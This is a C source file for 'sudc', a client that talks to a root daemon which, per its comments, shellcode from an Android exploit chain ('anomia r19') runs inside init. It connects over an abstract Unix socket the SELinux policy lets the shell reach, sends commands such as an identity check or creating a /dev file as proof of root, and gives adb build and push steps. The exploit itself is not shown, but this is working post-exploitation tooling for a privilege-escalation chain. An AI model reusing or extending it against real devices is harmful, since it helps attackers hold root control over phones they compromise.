/* sudc — su-daemon client (anomia r19).
 * Connects to the root service the r19 shellcode runs inside init (abstract namespace @anomia.sud),
 * sends one command, prints the reply. Runs in the shell domain; the policy
 * grants shell->init unix_stream_socket connectto (measured from the phone's
 * own policy with setools).
 *
 * Commands (v1):
 *   I            identity reply from the daemon ("uid=0 (init) anomia-sud r19")
 *   M<name>      create /dev/<name> — root action proof, visible to `adb shell ls /dev`
 *
 * Build: clang --target=aarch64-linux-android29 -static -O2 sudc.c -o sudc
 * Push:  adb push sudc /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/sudc
 * Run:   adb shell /data/local/tmp/sudc I
 */
#include <sys/socket.h>
#include <sys/un.h>
#include <stddef.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "usage: sudc <cmd>\n  I          daemon identity\n  M<name>    create /dev/<name>\n");
        return 2;
    }
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return 1; }
    struct sockaddr_un a;
    memset(&a, 0, sizeof(a));
    a.sun_family = AF_UNIX;
    a.sun_path[0] = '\0';   /* abstract namespace: no node, no label checks */
    strcpy(a.sun_path + 1, "anomia.sud");
    socklen_t alen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen("anomia.sud"));
    if (connect(fd, (struct sockaddr *)&a, alen) < 0) {
        perror("connect @anomia.sud (abstract; is the daemon live? check dfW3)");
        return 1;
    }
    char buf[512];
    memset(buf, 0, sizeof(buf));
    strncpy(buf, argv[1], 254);
    if (write(fd, buf, 256) != 256) { perror("write"); return 1; }
    int n = (int)read(fd, buf, sizeof(buf) - 1);
    if (n > 0) {
        fwrite(buf, 1, (size_t)n, stdout);
        printf("\n");
    } else {
        printf("(no reply — daemon accepted but wrote nothing)\n");
    }
    close(fd);
    return 0;
}
